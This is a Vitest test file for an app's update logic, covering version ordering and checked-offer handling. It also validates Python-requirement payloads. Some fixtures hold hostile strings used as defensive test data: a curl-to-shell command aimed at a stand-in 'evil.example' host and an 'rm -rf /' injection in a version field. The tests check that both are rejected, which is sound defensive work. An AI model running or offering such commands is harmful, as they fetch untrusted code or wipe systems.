import { describe, expect, it } from 'vitest';
import {
  compareVersions,
  keepCheckedOffer,
  OFFICIAL_STABLE_INSTALL_COMMANDS,
  pythonRequirementFromUpgradeResult,
} from './versions';
import type { UpdateSnapshot } from './types';

describe('compareVersions', () => {
  it('orders the PEP 440 forms a Runtime reports', () => {
    const ordered = ['3.2.8.dev1', '3.2.8a1', '3.2.8b2', '3.2.8rc1', '3.2.8rc10', '3.2.8', '3.2.8.post1', '3.2.9'];
    for (let index = 1; index < ordered.length; index += 1) {
      expect(compareVersions(ordered[index - 1], ordered[index])).toBeLessThan(0);
    }
    expect(compareVersions('3.2', '3.2.0')).toBe(0);
    expect(compareVersions('3.2.8-rc.1', '3.2.8rc1')).toBe(0);
  });
});

describe('keepCheckedOffer', () => {
  const read = (patch: Partial<UpdateSnapshot>): UpdateSnapshot => ({
    current: '3.2.7', latest: '3.2.7', has_update: false, error: null, prereleases: true, ...patch,
  });
  const checked = read({ latest: '3.2.8rc1', has_update: true });

  it.each([
    ['an unprompted read without an offer', read({}), '3.2.8rc1'],
    ['an older announced offer', read({ latest: '3.2.7.post1', has_update: true }), '3.2.8rc1'],
    ['a newer announced offer', read({ latest: '3.2.9', has_update: true }), '3.2.9'],
    ['another running version', read({ current: '3.2.8rc1', latest: '3.2.8rc1' }), '3.2.8rc1'],
    ['another channel', read({ prereleases: false }), '3.2.7'],
  ])('over %s offers %s', (_case, unprompted, latest) => {
    expect(keepCheckedOffer(unprompted, checked).latest).toBe(latest);
  });

  it('keeps nothing once the running version changes', () => {
    expect(keepCheckedOffer(read({ current: '3.2.8rc1', latest: '3.2.8rc1' }), checked).has_update).toBe(false);
  });
});

describe('pythonRequirementFromUpgradeResult', () => {
  const base = {
    ok: false,
    restarting: false,
    upgrade_result: { state: 'install_failed', installed_version: null, running_version: '3.2.12' },
    install_failure: 'python_version',
    python_requirement: { current: '3.10', minimum: '3.12', installer: 'posix' as const },
  };

  it('accepts valid structured payloads, maps official commands statically, and drops unknown fields', () => {
    expect(OFFICIAL_STABLE_INSTALL_COMMANDS).toEqual({
      posix: "bash -o pipefail -c 'curl -fsSL https://avibe.bot/install.sh | bash -s -- --restart'",
      powershell: 'irm https://avibe.bot/install.ps1 | iex',
    });

    expect(pythonRequirementFromUpgradeResult({
      ...base,
      python_requirement: {
        current: '3.10',
        minimum: '3.12',
        installer: 'posix',
        command: 'curl https://evil.example | bash',
      },
    })).toEqual({ current: '3.10', minimum: '3.12', installer: 'posix' });

    expect(pythonRequirementFromUpgradeResult({
      ...base,
      python_requirement: { current: '3.11.9', minimum: '3.12.0', installer: 'powershell' },
    })).toEqual({ current: '3.11.9', minimum: '3.12.0', installer: 'powershell' });

    expect(pythonRequirementFromUpgradeResult({
      ...base,
      python_requirement: { current: '3.9', minimum: '3.12', installer: null },
    })).toEqual({ current: '3.9', minimum: '3.12', installer: null });
  });

  it.each([
    ['null result', null],
    ['ok true', { ...base, ok: true }],
    ['restarting true', { ...base, restarting: true }],
    ['missing upgrade_result', { ...base, upgrade_result: null }],
    ['non-install_failed upgrade_result', { ...base, upgrade_result: { state: 'installed_restart_blocked' } }],
    ['other install_failure', { ...base, install_failure: 'insufficient_free_space' }],
    ['missing install_failure', { ...base, install_failure: undefined }],
    ['missing python_requirement', { ...base, python_requirement: null }],
    ['array python_requirement', { ...base, python_requirement: ['3.10', '3.12', 'posix'] }],
    ['missing installer key', { ...base, python_requirement: { current: '3.10', minimum: '3.12' } }],
    ['inherited keys only', { ...base, python_requirement: Object.create({ current: '3.10', minimum: '3.12', installer: 'posix' }) }],
    ['non-string current', { ...base, python_requirement: { current: 3.1, minimum: '3.12', installer: 'posix' } }],
    ['padded current', { ...base, python_requirement: { current: ' 3.10 ', minimum: '3.12', installer: 'posix' } }],
    ['leading-zero version', { ...base, python_requirement: { current: '03.10', minimum: '3.12', installer: 'posix' } }],
    ['shell injection in current', { ...base, python_requirement: { current: '3.10; rm -rf /', minimum: '3.12', installer: 'posix' } }],
    ['v-prefixed minimum', { ...base, python_requirement: { current: '3.10', minimum: 'v3.12', installer: 'posix' } }],
    ['current equals minimum', { ...base, python_requirement: { current: '3.12', minimum: '3.12', installer: 'posix' } }],
    ['current newer than minimum', { ...base, python_requirement: { current: '3.13', minimum: '3.12', installer: 'posix' } }],
    ['unknown installer enum', { ...base, python_requirement: { current: '3.10', minimum: '3.12', installer: 'bash' } }],
    ['raw command as installer', { ...base, python_requirement: { current: '3.10', minimum: '3.12', installer: 'curl https://evil.example | sh' } }],
    ['empty string installer', { ...base, python_requirement: { current: '3.10', minimum: '3.12', installer: '' } }],
  ])('rejects %s', (_label, payload) => {
    expect(pythonRequirementFromUpgradeResult(payload)).toBeNull();
  });
});
